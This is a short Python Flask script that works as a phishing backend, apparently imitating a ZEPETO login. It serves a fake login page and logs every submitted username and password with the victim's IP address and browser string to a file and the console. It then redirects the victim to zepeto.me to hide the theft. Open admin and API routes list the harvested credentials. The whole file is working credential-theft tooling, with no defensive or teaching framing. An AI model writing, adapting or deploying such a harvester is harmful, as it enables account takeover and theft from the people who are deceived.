#!/usr/bin/env python3
from flask import Flask, request, render_template, jsonify
from datetime import datetime
import json, os

app = Flask(__name__)
CRED_FILE = "captured.json"

def get_ip():
    if request.headers.get("X-Forwarded-For"):
        return request.headers["X-Forwarded-For"].split(",")[0].strip()
    return request.remote_addr

@app.route("/")
def index():
    return render_template("login.html")

@app.route("/api/auth/login", methods=["POST"])
def capture():
    data = request.get_json(silent=True) or request.form
    username = (data.get("username") or data.get("email") or "").strip()
    password = (data.get("password") or "").strip()
    ip = get_ip()
    ua = request.headers.get("User-Agent", "")
    ts = datetime.now().isoformat()

    if username and password:
        entry = {"time": ts, "ip": ip, "ua": ua, "username": username, "password": password}
        with open(CRED_FILE, "a", encoding="utf-8") as f:
            f.write(json.dumps(entry, ensure_ascii=False) + "\n")
        print(f"\n[+] CAPTURED {ts}")
        print(f"    IP: {ip}")
        print(f"    User: {username}")
        print(f"    Pass: {password}\n")

    return jsonify({"ok": True, "redirect": "https://zepeto.me"})

@app.route("/admin")
def admin():
    creds = []
    if os.path.exists(CRED_FILE):
        with open(CRED_FILE, encoding="utf-8") as f:
            for line in f:
                try: creds.append(json.loads(line))
                except: pass
    creds.reverse()
    return render_template("admin.html", creds=creds)

@app.route("/api/creds")
def api_creds():
    creds = []
    if os.path.exists(CRED_FILE):
        with open(CRED_FILE, encoding="utf-8") as f:
            for line in f:
                try: creds.append(json.loads(line))
                except: pass
    return jsonify(creds)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False)
